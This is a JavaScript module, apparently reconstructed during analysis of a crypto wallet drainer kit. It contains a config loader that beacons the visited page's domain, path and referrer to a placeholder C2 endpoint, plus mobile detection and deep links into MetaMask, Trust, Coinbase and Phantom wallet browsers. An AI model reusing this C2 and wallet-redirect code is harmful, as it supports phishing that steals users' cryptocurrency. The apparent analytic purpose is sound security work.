/**
 * MODULE: Config Loader — Runtime config fetch (non-hard-coded mode only)
 * CONFIRMED — Only included when Hard Code is OFF.
 * Evidence: File 04 (dual-mode), file 08 (C2 Architecture Mode 2).
 */
const _configLoader = (function() {
  let _config = null;
  const C2_ENDPOINT = "__C2_DOMAIN__";

  async function load() {
    if (_config) return _config;

    try {
      const resp = await fetch(`${C2_ENDPOINT}/api/config`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          domain: window.location.hostname,
          path: window.location.pathname,
          ref: document.referrer || null
        })
      });

      if (!resp.ok) throw new Error("Config fetch failed");
      _config = await resp.json();
      return _config;
    } catch(e) {
      return null;
    }
  }

  function get(key) {
    return _config?.[key];
  }

  const isMobile = () =>
    /android|iphone|ipad|ipod|mobile/i.test(navigator.userAgent) ||
    matchMedia('(pointer: coarse)').matches;

  function deepLink(key) {
    const url = location.href;
    const enc = encodeURIComponent(url);
    return {
      metamask: `https://metamask.app.link/dapp/${location.host}${location.pathname}${location.search}`,
      trust: `https://link.trustwallet.com/open_url?coin_id=60&url=${enc}`,
      coinbase: `https://go.cb-w.com/dapp?cb_url=${enc}`,
      phantom: `https://phantom.app/ul/browse/${enc}`,
      ledger: null,
    }[key] ?? null;
  }

  // experimental default
  if (!_config) _config = {};
  if (!_config.experimental) _config.experimental = { 'custom-on-mobile': true };

  return { load, get, isMobile, deepLink };
})();
